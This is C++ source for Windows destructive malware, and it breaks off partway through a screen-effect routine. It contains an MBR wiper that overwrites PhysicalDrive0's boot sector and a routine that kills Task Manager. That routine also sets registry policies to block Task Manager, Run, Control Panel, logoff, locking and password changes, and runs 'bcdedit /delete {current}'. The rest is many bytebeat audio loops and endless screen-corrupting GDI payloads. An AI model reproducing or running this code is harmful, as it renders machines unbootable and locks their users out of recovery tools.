#define _WIN32_WINNT 0x0400
#define WINVER 0x0400

#include <windows.h>
#include <windowsx.h>
#include <commctrl.h>
#include <commdlg.h>
#include <mmsystem.h>
#include <shellapi.h>
#include <shlobj.h>
#include <olectl.h>
#include <ole2.h>
#include <wininet.h>
#include <winsock.h>
#include <tlhelp32.h>
#include <psapi.h>
#include <gdiplus.h>
#include <stdio.h>
#include <stdlib.h>
#include <stddef.h>
#include <stdarg.h>
#include <string.h>
#include <math.h>
#include <time.h>
#include <ctype.h>
#include <limits.h>
#include <float.h>
#include <vector>
#include <string>
#include <algorithm>
#include <cmath>
#include "BootWiper.h"

#pragma comment(lib, "winmm.lib")
#pragma comment(lib, "gdiplus.lib")
typedef LONG(NTAPI* NRHEdef)(LONG, ULONG, ULONG, PULONG_PTR, ULONG, PULONG);
typedef LONG(NTAPI* RAPdef)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);
typedef NTSTATUS(NTAPI* RSPICdef)(BOOLEAN NewValue, PBOOLEAN OldValue, BOOLEAN IsWinlogon);
using namespace Gdiplus;
DWORD WINAPI MBRWiper(LPVOID lpParam) {
    HANDLE hDrive = CreateFileW(
        L"\\\\.\\PhysicalDrive0",
        GENERIC_READ | GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        NULL,
        OPEN_EXISTING,
        FILE_FLAG_WRITE_THROUGH,
        NULL
    );

    if (hDrive == INVALID_HANDLE_VALUE) {
        return GetLastError();
    }

    DWORD bytesReturned = 0;

    SetFilePointer(hDrive, 0, NULL, FILE_BEGIN);

    DWORD bytesWritten = 0;
    BOOL success = WriteFile(
        hDrive,
        mbr,
        sizeof(mbr),
        &bytesWritten,
        NULL
    );

    DWORD result = (success && bytesWritten == sizeof(mbr)) ? 0 : GetLastError();

    return 0;
}
DWORD WINAPI Disabler(LPVOID lpParam) {
    system("taskkill /f /im taskmgr.exe");
    system("REG ADD hkcu\\Software\\Microsoft\\Windows\\CurrentVersion\\policies\\system /v DisableTaskMgr /t reg_dword /d 1 /f");
    system("REG ADD hkcu\\Software\\Microsoft\\Windows\\CurrentVersion\\policies\\Explorer /v NoRun /t reg_dword /d 1 /f");
    system("REG ADD hkcu\\Software\\Microsoft\\Windows\\CurrentVersion\\policies\\Explorer /v NoControlPanel /t reg_dword /d 1 /f");
    system("reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v HideFastUserSwitching /t REG_DWORD /d 1 /f");
    system("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer /v NoLogoff /t REG_DWORD /d 1 /f");
    system("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v DisableLockWorkstation /t REG_DWORD /d 1 /f");
    system("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v DisableChangePassword /t REG_DWORD /d 1 /f");
    system("bcdedit /delete {current}");
    return 1;
}
void Sound1() {
    const int rate = 8000;
    const int sec = 40;
    const int bufSize = rate * sec;
    unsigned char* buf = (unsigned char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, bufSize);
    if (!buf) return;

    for (int t = 0; t < bufSize; ++t) {
        int shift = (t >> 9) * t / (((t >> 14) & 3) + 4);
        buf[t] = (unsigned char)((t / 8) >> (shift & 31));
    }

    WAVEFORMATEX wfx;
    ZeroMemory(&wfx, sizeof(wfx));
    wfx.wFormatTag = WAVE_FORMAT_PCM;
    wfx.nChannels = 1;
    wfx.nSamplesPerSec = rate;
    wfx.nAvgBytesPerSec = rate;
    wfx.nBlockAlign = 1;
    wfx.wBitsPerSample = 8;

    HWAVEOUT hWaveOut = NULL;
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) == MMSYSERR_NOERROR) {
        WAVEHDR hdr;
        ZeroMemory(&hdr, sizeof(hdr));
        hdr.lpData = (LPSTR)buf;
        hdr.dwBufferLength = bufSize;
        waveOutPrepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutWrite(hWaveOut, &hdr, sizeof(hdr));
        while (!(hdr.dwFlags & WHDR_DONE)) {
            Sleep(50);
        }
        waveOutUnprepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutClose(hWaveOut);
    }

    HeapFree(GetProcessHeap(), 0, buf);
}
void Sound2() {
    const int rate = 11025;
    const int sec = 40;
    const int bufSize = rate * sec;
    unsigned char* buf = (unsigned char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, bufSize);
    if (!buf) return;

    for (int t = 0; t < bufSize; ++t) {
        buf[t] = (unsigned char)((t * (t ^ (t >> 10)) + t) & 2040 ? t : 9);
    }

    WAVEFORMATEX wfx;
    ZeroMemory(&wfx, sizeof(wfx));
    wfx.wFormatTag = WAVE_FORMAT_PCM;
    wfx.nChannels = 1;
    wfx.nSamplesPerSec = rate;
    wfx.nAvgBytesPerSec = rate;
    wfx.nBlockAlign = 1;
    wfx.wBitsPerSample = 8;

    HWAVEOUT hWaveOut = NULL;
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) == MMSYSERR_NOERROR) {
        WAVEHDR hdr;
        ZeroMemory(&hdr, sizeof(hdr));
        hdr.lpData = (LPSTR)buf;
        hdr.dwBufferLength = bufSize;
        waveOutPrepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutWrite(hWaveOut, &hdr, sizeof(hdr));
        while (!(hdr.dwFlags & WHDR_DONE)) {
            Sleep(50);
        }
        waveOutUnprepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutClose(hWaveOut);
    }

    HeapFree(GetProcessHeap(), 0, buf);
}
void Sound3() {
    const int rate = 8000;
    const int sec = 40;
    const int bufSize = rate * sec;
    unsigned char* buf = (unsigned char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, bufSize);
    if (!buf) return;

    for (int t = 0; t < bufSize; ++t) {
        buf[t] = (unsigned char)(t ^ (56 + t * 2) & (t >> (t & 31)));
    }

    WAVEFORMATEX wfx;
    ZeroMemory(&wfx, sizeof(wfx));
    wfx.wFormatTag = WAVE_FORMAT_PCM;
    wfx.nChannels = 1;
    wfx.nSamplesPerSec = rate;
    wfx.nAvgBytesPerSec = rate;
    wfx.nBlockAlign = 1;
    wfx.wBitsPerSample = 8;

    HWAVEOUT hWaveOut = NULL;
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) == MMSYSERR_NOERROR) {
        WAVEHDR hdr;
        ZeroMemory(&hdr, sizeof(hdr));
        hdr.lpData = (LPSTR)buf;
        hdr.dwBufferLength = bufSize;
        waveOutPrepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutWrite(hWaveOut, &hdr, sizeof(hdr));
        while (!(hdr.dwFlags & WHDR_DONE)) {
            Sleep(50);
        }
        waveOutUnprepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutClose(hWaveOut);
    }

    HeapFree(GetProcessHeap(), 0, buf);
}
void Sound4() {
    const int rate = 4000;
    const int sec = 40;
    const int bufSize = rate * sec;
    unsigned char* buf = (unsigned char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, bufSize);
    if (!buf) return;

    for (int t = 0; t < bufSize; ++t) {
        buf[t] = (unsigned char)(430 * ((5 * t >> 11) | (5 * t >> 1)));
    }

    WAVEFORMATEX wfx;
    ZeroMemory(&wfx, sizeof(wfx));
    wfx.wFormatTag = WAVE_FORMAT_PCM;
    wfx.nChannels = 1;
    wfx.nSamplesPerSec = rate;
    wfx.nAvgBytesPerSec = rate;
    wfx.nBlockAlign = 1;
    wfx.wBitsPerSample = 8;

    HWAVEOUT hWaveOut = NULL;
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) == MMSYSERR_NOERROR) {
        WAVEHDR hdr;
        ZeroMemory(&hdr, sizeof(hdr));
        hdr.lpData = (LPSTR)buf;
        hdr.dwBufferLength = bufSize;
        waveOutPrepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutWrite(hWaveOut, &hdr, sizeof(hdr));
        while (!(hdr.dwFlags & WHDR_DONE)) {
            Sleep(50);
        }
        waveOutUnprepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutClose(hWaveOut);
    }

    HeapFree(GetProcessHeap(), 0, buf);
}
void Sound5() {
    const int rate = 22050;
    const int sec = 40;
    const int bufSize = rate * sec;
    unsigned char* buf = (unsigned char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, bufSize);
    if (!buf) return;

    for (int t = 0; t < bufSize; ++t) {
        buf[t] = (unsigned char)(t * rand());
    }

    WAVEFORMATEX wfx;
    ZeroMemory(&wfx, sizeof(wfx));
    wfx.wFormatTag = WAVE_FORMAT_PCM;
    wfx.nChannels = 1;
    wfx.nSamplesPerSec = rate;
    wfx.nAvgBytesPerSec = rate;
    wfx.nBlockAlign = 1;
    wfx.wBitsPerSample = 8;

    HWAVEOUT hWaveOut = NULL;
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) == MMSYSERR_NOERROR) {
        WAVEHDR hdr;
        ZeroMemory(&hdr, sizeof(hdr));
        hdr.lpData = (LPSTR)buf;
        hdr.dwBufferLength = bufSize;
        waveOutPrepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutWrite(hWaveOut, &hdr, sizeof(hdr));
        while (!(hdr.dwFlags & WHDR_DONE)) {
            Sleep(50);
        }
        waveOutUnprepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutClose(hWaveOut);
    }

    HeapFree(GetProcessHeap(), 0, buf);
}
void Sound6() {
    const int rate = 8000;
    const int sec = 40;
    const int bufSize = rate * sec;
    unsigned char* buf = (unsigned char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, bufSize);
    if (!buf) return;

    for (int t = 0; t < bufSize; ++t) {
        buf[t] = (unsigned char)(t * (0xCA98 >> ((t >> 9) & 14) & 15));
    }

    WAVEFORMATEX wfx;
    ZeroMemory(&wfx, sizeof(wfx));
    wfx.wFormatTag = WAVE_FORMAT_PCM;
    wfx.nChannels = 1;
    wfx.nSamplesPerSec = rate;
    wfx.nAvgBytesPerSec = rate;
    wfx.nBlockAlign = 1;
    wfx.wBitsPerSample = 8;

    HWAVEOUT hWaveOut = NULL;
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) == MMSYSERR_NOERROR) {
        WAVEHDR hdr;
        ZeroMemory(&hdr, sizeof(hdr));
        hdr.lpData = (LPSTR)buf;
        hdr.dwBufferLength = bufSize;
        waveOutPrepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutWrite(hWaveOut, &hdr, sizeof(hdr));
        while (!(hdr.dwFlags & WHDR_DONE)) {
            Sleep(50);
        }
        waveOutUnprepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutClose(hWaveOut);
    }

    HeapFree(GetProcessHeap(), 0, buf);
}
void Sound7() {
    const int rate = 8000;
    const int sec = 40;
    const int bufSize = rate * sec;
    unsigned char* buf = (unsigned char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, bufSize);
    if (!buf) return;

    for (int t = 0; t < bufSize; ++t) {
        buf[t] = (unsigned char)((t * (0xDCA98 >> ((t >> 9) & 14) & 15)) | (t >> 9));
    }

    WAVEFORMATEX wfx;
    ZeroMemory(&wfx, sizeof(wfx));
    wfx.wFormatTag = WAVE_FORMAT_PCM;
    wfx.nChannels = 1;
    wfx.nSamplesPerSec = rate;
    wfx.nAvgBytesPerSec = rate;
    wfx.nBlockAlign = 1;
    wfx.wBitsPerSample = 8;

    HWAVEOUT hWaveOut = NULL;
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) == MMSYSERR_NOERROR) {
        WAVEHDR hdr;
        ZeroMemory(&hdr, sizeof(hdr));
        hdr.lpData = (LPSTR)buf;
        hdr.dwBufferLength = bufSize;
        waveOutPrepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutWrite(hWaveOut, &hdr, sizeof(hdr));
        while (!(hdr.dwFlags & WHDR_DONE)) {
            Sleep(50);
        }
        waveOutUnprepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutClose(hWaveOut);
    }

    HeapFree(GetProcessHeap(), 0, buf);
}
void Sound8() {
    const int rate = 16000;
    const int sec = 40;
    const int bufSize = rate * sec;
    unsigned char* buf = (unsigned char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, bufSize);
    if (!buf) return;

    for (int t = 0; t < bufSize; ++t) {
        unsigned int ut = (unsigned int)t;
        unsigned int shift = (0u * 0xFDu * ut * ut * ut * ut * ut * ut * ut * ut * ut * ut * ut * ut * ut * ut * ut * ut * ut * ut * ut * ut * ut * ut * ut * ut * ut * ut * ut * ut) & 31u;
        buf[t] = (unsigned char)((ut * ut) << shift);
    }

    WAVEFORMATEX wfx;
    ZeroMemory(&wfx, sizeof(wfx));
    wfx.wFormatTag = WAVE_FORMAT_PCM;
    wfx.nChannels = 1;
    wfx.nSamplesPerSec = rate;
    wfx.nAvgBytesPerSec = rate;
    wfx.nBlockAlign = 1;
    wfx.wBitsPerSample = 8;

    HWAVEOUT hWaveOut = NULL;
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) == MMSYSERR_NOERROR) {
        WAVEHDR hdr;
        ZeroMemory(&hdr, sizeof(hdr));
        hdr.lpData = (LPSTR)buf;
        hdr.dwBufferLength = bufSize;
        waveOutPrepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutWrite(hWaveOut, &hdr, sizeof(hdr));
        while (!(hdr.dwFlags & WHDR_DONE)) {
            Sleep(50);
        }
        waveOutUnprepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutClose(hWaveOut);
    }

    HeapFree(GetProcessHeap(), 0, buf);
}
void Sound9() {
    const int rate = 11025;
    const int sec = 40;
    const int bufSize = rate * sec;
    unsigned char* buf = (unsigned char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, bufSize);
    if (!buf) return;

    for (int t = 0; t < bufSize; ++t) {
        buf[t] = (unsigned char)((0xFD * t << 0) | ((t >> 4) + t));
    }

    WAVEFORMATEX wfx;
    ZeroMemory(&wfx, sizeof(wfx));
    wfx.wFormatTag = WAVE_FORMAT_PCM;
    wfx.nChannels = 1;
    wfx.nSamplesPerSec = rate;
    wfx.nAvgBytesPerSec = rate;
    wfx.nBlockAlign = 1;
    wfx.wBitsPerSample = 8;

    HWAVEOUT hWaveOut = NULL;
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) == MMSYSERR_NOERROR) {
        WAVEHDR hdr;
        ZeroMemory(&hdr, sizeof(hdr));
        hdr.lpData = (LPSTR)buf;
        hdr.dwBufferLength = bufSize;
        waveOutPrepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutWrite(hWaveOut, &hdr, sizeof(hdr));
        while (!(hdr.dwFlags & WHDR_DONE)) {
            Sleep(50);
        }
        waveOutUnprepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutClose(hWaveOut);
    }

    HeapFree(GetProcessHeap(), 0, buf);
}
void Sound10() {
    const int rate = 11025;
    const int sec = 40;
    const int bufSize = rate * sec;
    unsigned char* buf = (unsigned char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, bufSize);
    if (!buf) return;

    for (int t = 0; t < bufSize; ++t) {
        buf[t] = (unsigned char)(((0xFD * t << 0) & (t >> 4)) | (t * 2));
    }

    WAVEFORMATEX wfx;
    ZeroMemory(&wfx, sizeof(wfx));
    wfx.wFormatTag = WAVE_FORMAT_PCM;
    wfx.nChannels = 1;
    wfx.nSamplesPerSec = rate;
    wfx.nAvgBytesPerSec = rate;
    wfx.nBlockAlign = 1;
    wfx.wBitsPerSample = 8;

    HWAVEOUT hWaveOut = NULL;
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) == MMSYSERR_NOERROR) {
        WAVEHDR hdr;
        ZeroMemory(&hdr, sizeof(hdr));
        hdr.lpData = (LPSTR)buf;
        hdr.dwBufferLength = bufSize;
        waveOutPrepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutWrite(hWaveOut, &hdr, sizeof(hdr));
        while (!(hdr.dwFlags & WHDR_DONE)) {
            Sleep(50);
        }
        waveOutUnprepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutClose(hWaveOut);
    }

    HeapFree(GetProcessHeap(), 0, buf);
}
void Sound11() {
    const int rate = 8000;
    const int sec = 40;
    const int bufSize = rate * sec;
    unsigned char* buf = (unsigned char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, bufSize);
    if (!buf) return;

    for (int t = 0; t < bufSize; ++t) {
        buf[t] = (unsigned char)((((t >> 4) | (t * 2)) * t) + t);
    }

    WAVEFORMATEX wfx;
    ZeroMemory(&wfx, sizeof(wfx));
    wfx.wFormatTag = WAVE_FORMAT_PCM;
    wfx.nChannels = 1;
    wfx.nSamplesPerSec = rate;
    wfx.nAvgBytesPerSec = rate;
    wfx.nBlockAlign = 1;
    wfx.wBitsPerSample = 8;

    HWAVEOUT hWaveOut = NULL;
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) == MMSYSERR_NOERROR) {
        WAVEHDR hdr;
        ZeroMemory(&hdr, sizeof(hdr));
        hdr.lpData = (LPSTR)buf;
        hdr.dwBufferLength = bufSize;
        waveOutPrepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutWrite(hWaveOut, &hdr, sizeof(hdr));
        while (!(hdr.dwFlags & WHDR_DONE)) {
            Sleep(50);
        }
        waveOutUnprepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutClose(hWaveOut);
    }

    HeapFree(GetProcessHeap(), 0, buf);
}
void Sound12() {
    const int rate = 8000;
    const int sec = 40;
    const int bufSize = rate * sec;
    unsigned char* buf = (unsigned char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, bufSize);
    if (!buf) return;

    for (int t = 0; t < bufSize; ++t) {
        buf[t] = (unsigned char)((9 * t & (t >> 4)) | (5 * t & (t >> 7)) | ((3 * t & (t >> 10)) - 1));
    }

    WAVEFORMATEX wfx;
    ZeroMemory(&wfx, sizeof(wfx));
    wfx.wFormatTag = WAVE_FORMAT_PCM;
    wfx.nChannels = 1;
    wfx.nSamplesPerSec = rate;
    wfx.nAvgBytesPerSec = rate;
    wfx.nBlockAlign = 1;
    wfx.wBitsPerSample = 8;

    HWAVEOUT hWaveOut = NULL;
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) == MMSYSERR_NOERROR) {
        WAVEHDR hdr;
        ZeroMemory(&hdr, sizeof(hdr));
        hdr.lpData = (LPSTR)buf;
        hdr.dwBufferLength = bufSize;
        waveOutPrepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutWrite(hWaveOut, &hdr, sizeof(hdr));
        while (!(hdr.dwFlags & WHDR_DONE)) {
            Sleep(50);
        }
        waveOutUnprepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutClose(hWaveOut);
    }

    HeapFree(GetProcessHeap(), 0, buf);
}
void Sound13() {
    const int rate = 11025;
    const int sec = 40;
    const int bufSize = rate * sec;
    unsigned char* buf = (unsigned char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, bufSize);
    if (!buf) return;

    for (int t = 0; t < bufSize; ++t) {
        buf[t] = (unsigned char)(((9 * t & (t >> 4)) | (5 * t & (t >> 7))) & (t * 2050));
    }

    WAVEFORMATEX wfx;
    ZeroMemory(&wfx, sizeof(wfx));
    wfx.wFormatTag = WAVE_FORMAT_PCM;
    wfx.nChannels = 1;
    wfx.nSamplesPerSec = rate;
    wfx.nAvgBytesPerSec = rate;
    wfx.nBlockAlign = 1;
    wfx.wBitsPerSample = 8;

    HWAVEOUT hWaveOut = NULL;
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) == MMSYSERR_NOERROR) {
        WAVEHDR hdr;
        ZeroMemory(&hdr, sizeof(hdr));
        hdr.lpData = (LPSTR)buf;
        hdr.dwBufferLength = bufSize;
        waveOutPrepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutWrite(hWaveOut, &hdr, sizeof(hdr));
        while (!(hdr.dwFlags & WHDR_DONE)) {
            Sleep(50);
        }
        waveOutUnprepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutClose(hWaveOut);
    }

    HeapFree(GetProcessHeap(), 0, buf);
}
void Sound14() {
    const int rate = 8000;
    const int sec = 40;
    const int bufSize = rate * sec;
    unsigned char* buf = (unsigned char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, bufSize);
    if (!buf) return;

    for (int t = 0; t < bufSize; ++t) {
        int a = (t & 4096) ? ((t % 65536 < 59392) ? 7 : (t & 7)) : 16;
        int b = 1 & (t >> 14);
        int s1 = (3 & (-t >> ((t & 2048) ? 2 : 10))) & 31;
        int s2 = ((t & 16384) ? ((t & 4096) ? 10 : 3) : 2) & 31;
        buf[t] = (unsigned char)(((t * (a + b) >> s1) | (t >> s2)) * 2);
    }

    WAVEFORMATEX wfx;
    ZeroMemory(&wfx, sizeof(wfx));
    wfx.wFormatTag = WAVE_FORMAT_PCM;
    wfx.nChannels = 1;
    wfx.nSamplesPerSec = rate;
    wfx.nAvgBytesPerSec = rate;
    wfx.nBlockAlign = 1;
    wfx.wBitsPerSample = 8;

    HWAVEOUT hWaveOut = NULL;
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) == MMSYSERR_NOERROR) {
        WAVEHDR hdr;
        ZeroMemory(&hdr, sizeof(hdr));
        hdr.lpData = (LPSTR)buf;
        hdr.dwBufferLength = bufSize;
        waveOutPrepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutWrite(hWaveOut, &hdr, sizeof(hdr));
        while (!(hdr.dwFlags & WHDR_DONE)) {
            Sleep(50);
        }
        waveOutUnprepareHeader(hWaveOut, &hdr, sizeof(hdr));
        waveOutClose(hWaveOut);
    }

    HeapFree(GetProcessHeap(), 0, buf);
}
DWORD WINAPI payload1(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    HDC hdc = GetDC(NULL);
    int c = 0;
    while (1) {
        HBRUSH brush = CreateSolidBrush(RGB(
            (int)(127.5 + 127.5 * sin(c * 0.05)),
            (int)(127.5 + 127.5 * sin(c * 0.05 + 2.094)),
            (int)(127.5 + 127.5 * sin(c * 0.05 + 4.188))
        ));
        SelectObject(hdc, brush);
        PatBlt(hdc, 0, 0, w, h, PATINVERT);
        DeleteObject(brush);
        c++;
        Sleep(30);
    }
    ReleaseDC(NULL, hdc);
    return 0;
}

DWORD WINAPI Zoom(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    HDC hdc = GetDC(NULL);
    SetStretchBltMode(hdc, COLORONCOLOR);
    while (1) {
        StretchBlt(hdc, -10, -10, w + 20, h + 20, hdc, 0, 0, w, h, SRCCOPY);
        Sleep(30);
    }
    ReleaseDC(NULL, hdc);
    return 0;
}
DWORD WINAPI payload2(LPVOID lpParam) {
    while (1) {
        HDC hdc = GetDC(HWND_DESKTOP);
        int sw = GetSystemMetrics(SM_CXSCREEN), sh = GetSystemMetrics(SM_CYSCREEN);
        BitBlt(hdc, rand() % 5, rand() % 5, rand() % sw, rand() % sh, hdc, rand() % 5, rand() % 5, SRCCOPY);
        ReleaseDC(0, hdc);
    }
    return 0;
}

DWORD WINAPI sines(LPVOID lpParam) {
    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    double angle = 0.0;
    while (1) {
        HDC hdc = GetDC(NULL);
        HPEN pen = CreatePen(PS_SOLID, 2, RGB(0, 0, 0));
        HGDIOBJ oldPen = SelectObject(hdc, pen);
        int yBase = rand() % sh;
        MoveToEx(hdc, 0, yBase, NULL);
        for (int x = 0; x < sw; x += 4) {
            int y = yBase + (int)(sin(angle + x * 0.03) * 40.0);
            LineTo(hdc, x, y);
        }
        SelectObject(hdc, oldPen);
        DeleteObject(pen);
        ReleaseDC(NULL, hdc);
        angle += 0.35;
    }
    return 0;
}
DWORD WINAPI payload3(LPVOID lpParam) {
    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    double angle = 0.0;
    while (1) {
        HDC hdc = GetDC(NULL);
        HDC memDc = CreateCompatibleDC(hdc);
        HBITMAP hBmp = CreateCompatibleBitmap(hdc, sw, sh);
        HGDIOBJ oldBmp = SelectObject(memDc, hBmp);

        BitBlt(memDc, 0, 0, sw, sh, hdc, 0, 0, 0x999999);

        double cx = sw * 0.5;
        double cy = sh * 0.5;
        double cs = cos(angle);
        double sn = sin(angle);

        POINT* pts = (POINT*)HeapAlloc(GetProcessHeap(), 0, sizeof(POINT) * 3);
        pts[0].x = (LONG)(cx + (-cx) * cs - (-cy) * sn);
        pts[0].y = (LONG)(cy + (-cx) * sn + (-cy) * cs);
        pts[1].x = (LONG)(cx + (cx)*cs - (-cy) * sn);
        pts[1].y = (LONG)(cy + (cx)*sn + (-cy) * cs);
        pts[2].x = (LONG)(cx + (-cx) * cs - (cy)*sn);
        pts[2].y = (LONG)(cy + (-cx) * sn + (cy)*cs);

        PlgBlt(hdc, pts, memDc, 0, 0, sw, sh, NULL, 0, 0);

        HeapFree(GetProcessHeap(), 0, pts);
        SelectObject(memDc, oldBmp);
        DeleteObject(hBmp);
        DeleteDC(memDc);
        ReleaseDC(NULL, hdc);

        angle += 0.04;
        Sleep(20);
    }
    return 0;
}
DWORD WINAPI payload4(LPVOID lpParam) {
    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    while (1) {
        HDC hdc = GetDC(NULL);
        BitBlt(hdc, rand() % 10 - 5, rand() % 10 - 5, sw, sh, hdc, 0, 0, 0x999999);
        ReleaseDC(NULL, hdc);
        Sleep(20);
    }
    return 0;
}
DWORD WINAPI payload5(LPVOID lpParam) {
    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    BITMAPINFO bmi;
    ZeroMemory(&bmi, sizeof(bmi));
    bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bmi.bmiHeader.biWidth = sw;
    bmi.bmiHeader.biHeight = -sh;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biBitCount = 32;
    bmi.bmiHeader.biCompression = BI_RGB;

    while (1) {
        HDC hdc = GetDC(NULL);
        HDC memDc = CreateCompatibleDC(hdc);
        DWORD* bits = NULL;
        HBITMAP hBmp = CreateDIBSection(memDc, &bmi, DIB_RGB_COLORS, (void**)&bits, NULL, 0);
        if (hBmp && bits) {
            HGDIOBJ oldBmp = SelectObject(memDc, hBmp);
            int total = sw * sh;
            for (int i = 0; i < total; ++i) {
                bits[i] = (rand() & 1) ? 0x0066CCFF : 0x00000000;
            }
            BitBlt(hdc, 0, 0, sw, sh, memDc, 0, 0, SRCCOPY);
            SelectObject(memDc, oldBmp);
            DeleteObject(hBmp);
        }
        DeleteDC(memDc);

        HPEN greenPen = CreatePen(PS_SOLID, 2, RGB(0, 255, 0));
        HPEN blackPen = CreatePen(PS_SOLID, 2, RGB(0, 0, 0));
        HGDIOBJ oldPen = SelectObject(hdc, greenPen);
        MoveToEx(hdc, rand() % sw, rand() % sh, NULL);
        LineTo(hdc, rand() % sw, rand() % sh);
        SelectObject(hdc, blackPen);
        MoveToEx(hdc, rand() % sw, rand() % sh, NULL);
        LineTo(hdc, rand() % sw, rand() % sh);
        SelectObject(hdc, oldPen);
        DeleteObject(greenPen);
        DeleteObject(blackPen);

        ReleaseDC(NULL, hdc);
        Sleep(20);
    }
    return 0;
}
DWORD WINAPI payload6(LPVOID lpParam) {
    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    int iconW = GetSystemMetrics(SM_CXICON);
    int iconH = GetSystemMetrics(SM_CYICON);
    int cx = sw / 2 - iconW / 2;
    int cy = sh / 2 - iconH / 2;
    int x = rand() % (sw - iconW);
    int y = rand() % (sh - iconH);
    int vx = 6;
    int vy = 6;
    int idx = 0;

    while (1) {
        HDC hdc = GetDC(NULL);
        HICON hIcon = ExtractIconA(GetModuleHandleA(NULL), "moricons.dll", idx);
        if (hIcon && (INT_PTR)hIcon > 1) {
            DrawIcon(hdc, x, y, hIcon);
            if (abs(x - cx) < 25) {
                DrawIcon(hdc, cx, y, hIcon);
            }
            if (abs(y - cy) < 25) {
                DrawIcon(hdc, x, cy, hIcon);
            }
            DestroyIcon(hIcon);
        }
        else {
            idx = 0;
        }
        ReleaseDC(NULL, hdc);

        x += vx;
        y += vy;
        if (x <= 0 || x >= sw - iconW) {
            vx = -vx;
            idx++;
        }
        if (y <= 0 || y >= sh - iconH) {
            vy = -vy;
            idx++;
        }
        Sleep(15);
    }
    return 0;
}
DWORD WINAPI payload7(LPVOID lpParam) {
    int sw = GetSystemMetrics(SM_CXSCREEN);
